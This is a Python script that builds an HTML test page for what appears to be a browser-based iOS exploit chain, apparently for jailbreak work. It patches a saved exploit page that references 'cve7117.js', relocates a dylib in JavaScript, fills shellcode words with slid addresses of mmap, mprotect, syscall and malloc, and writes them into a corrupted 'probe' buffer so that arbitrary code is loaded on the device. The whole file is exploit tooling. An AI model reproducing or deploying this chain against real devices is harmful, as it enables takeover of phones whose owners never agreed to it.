#!/usr/bin/env python3
"""Build a mapper test page from the device-proven dlopen page.

Usage: mkload.py <words.json> <out.html> [mode]
mode: loader (default) | pwn | log
"""
import json
import sys

words_file = sys.argv[1] if len(sys.argv) > 1 else "/tmp/stage0/loader_words.json"
out_file = sys.argv[2] if len(sys.argv) > 2 else "/tmp/maptest/run.html"
mode = sys.argv[3] if len(sys.argv) > 3 else "loader"

entry_name = sys.argv[4] if len(sys.argv) > 4 else "V0MAP.entry"

words = json.load(open(words_file))
slen = len(words) * 4
assert slen <= 0x400, slen

src = open("/tmp/live_run.html").read()

src = src.replace("'com.staturnz.procyon_1.0_iphoneos-arm.deb']",
                  "'com.staturnz.procyon_1.0_iphoneos-arm.deb','__procyon.tar']")

src = src.replace('if(!payloadData||!dylibData){ mark(\'RESULT noaddr\'); return; }',
                  'if(!dylibData){ mark(\'RESULT noaddr\'); return; }')

src = src.replace("window.__tessera_dylib=dylibBuf;",
                  "window.__tessera_dylib=dylibBuf;\n    dylibBuf=(function(b){var n=V0MAP.size+0x2000;if(b.length>=n)return b;var x=new Uint8Array(n);x.set(b);return x;})(dylibBuf);")
src = src.replace('<script src="cve7117.js?v=9"></script>',
                  '<script src="cve7117.js?v=9"></script>\n<script src="v0map.js?v=1"></script>')

anchor = "    mark('A3 p='+G.H(p)+' slide='+G.H(slide));\n"
assert anchor in src
fix = anchor + """
    // ---- relocate the image: binds now, rebases in the loader ----
    var u32w = function(o, v) { dylibBuf[o] = v & 255; dylibBuf[o+1] = (v>>8) & 255;
                               dylibBuf[o+2] = (v>>16) & 255; dylibBuf[o+3] = (v>>24) & 255; };
    for (var bi = 0; bi < V0MAP.binds.length; bi++) {
      var bb = V0MAP.binds[bi];
      u32w(bb[0], (bb[1] + slide) >>> 0);
    }
    for (var ri = 0; ri < V0MAP.rebases.length; ri++) {
      u32w(V0MAP.tab + ri * 4, V0MAP.rebases[ri]);
    }
    mark('RELOC binds=' + V0MAP.binds.length + ' rebases=' + V0MAP.rebases.length);
"""
src = src.replace(anchor, fix)

start = "    var getenv=((0x1a52c961+slide)|1)>>>0;"
i = src.index(start)
j = src.index("    for (var i=0;i<scw.length;i++) probe[(0x800/4)+i]=scw[i];", i)
j = src.index("\n", j) + 1

sent = {w & 0xff: i for i, w in enumerate(words) if 0x11111100 <= w <= 0x111111ff}

if mode == "loader":
    expr = {
        1: "(V0MAP.extra.mmap+slide)>>>0",
        2: "(V0MAP.extra.mprotect+slide)>>>0",
        3: "(V0MAP.extra.sysc+slide)>>>0",
        4: "(V0MAP.extra.syslog+slide)>>>0",
        5: "dylibData>>>0",
        6: "V0MAP.size",
        7: "0x1002",
        8: entry_name,
        9: "payloadData>>>0",
        10: "payload.length",
        11: "V0MAP.rebases.length",
        12: "(V0MAP.extra.error+slide)>>>0",
        14: "(dylibData + V0MAP.tab)>>>0",
        15: "(V0MAP.extra.malloc+slide)>>>0",
        16: "V0MAP.textend",
        17: "V0MAP.datasize",
        18: "0x1802",
        19: "dylibData>>>0",   # image base: mprotect/copy/rebase in place (no JIT pool dependency)
    }
else:
    # ad-hoc blobs patch their own syslog literal (sentinel 1)
    expr = {1: "(V0MAP.extra.syslog+slide)>>>0"}

patch = [(sent[k], expr[k]) for k in sorted(sent) if k in expr]
assert len(patch) == len(sent), (sent, expr)

blob_js = "    var scw=%s;\n" % json.dumps(words)
for idx, e in patch:
    blob_js += "    scw[%d]=%s;\n" % (idx, e)
blob_js += "    for (var i=0;i<scw.length;i++) probe[(0x800/4)+i]=scw[i];\n"
src = src[:i] + blob_js + src[j:]

stamp = int(__import__("os").path.getmtime("/tmp/maptest/v0rtex.dylib"))
src = src.replace("var dylibName='v0rtex.dylib';", "var dylibName='v0rtex.dylib?v=" + str(stamp) + "';")
src = src.replace("probe[C+k+3]=0x10c;", "probe[C+k+3]=%d;" % slen)
src = src.replace("probe[C+k+2]=0x10c;", "probe[C+k+2]=%d;" % slen)

open(out_file, "w").write(src)
print("wrote %s; blob %d bytes, patch %s" % (out_file, slen, patch))
